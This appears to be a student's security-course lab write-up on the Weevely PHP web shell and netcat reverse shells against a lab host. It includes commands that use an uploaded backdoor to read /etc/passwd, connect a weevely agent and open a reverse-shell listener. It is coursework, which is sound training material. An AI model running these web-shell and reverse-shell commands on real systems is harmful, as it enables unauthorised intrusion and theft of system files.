# Lab 8.1 - Weevely

## Provide a screenshot that shows the relevant tcp stream similar to the one below.  Create a capture filter on port 80 when you do so

Use the same backdoor we set up during week 7
```
curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/etc/passwd
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/ed59d619-e712-4132-83c9-b99621af3991)

## Investigate weevely (a tool in kali). Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot.  Provide a screenshot of your session.

Use the same method to upload the php agent as the backdoor in week 7

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/aa33d450-fb52-46a9-a86c-14550cf8bc43)

```
weevely http://10.0.5.25/upload/deane_weevly.php passwd1234
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c7c6bb6d-a88e-4a6b-9103-34bed5267167)

## Provide a screenshot similar to the one below that displays the encoded tcp stream from a weevely dump of /etc/passwd. Make sure to use a capture filter of port 80, to limit traffic.

Using the capture filter for `tcp port 80` and then filter by `tcp.stream eq 1` and run `cat /etc/passwd` on weevely agent


![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c323e149-840a-4ac0-9c82-a4231f8511f5)


# Lab 8.2 - Reverse Shells

Created a listener on tcp port 4449 on my kali box
```
nc -nlvp 4449
```
Template: `nc [IP address of listener] 4449`

`nc`: This is the Netcat command, a versatile networking tool used for reading from and writing to network connections using TCP or UDP.

> `-n`: This option tells Netcat not to do any DNS resolution. It ensures that Netcat doesn't try to resolve names, which can speed up operations and is useful when working with IP addresses directly.

> `-l`: This puts Netcat into listening mode, where it waits for incoming connections.

> `-v`: Verbose mode. Netcat will provide more detailed information about the connection and any data that is received.

`-p 4449`: This specifies the port number on which Netcat will listen. In this case, it's port 4449.
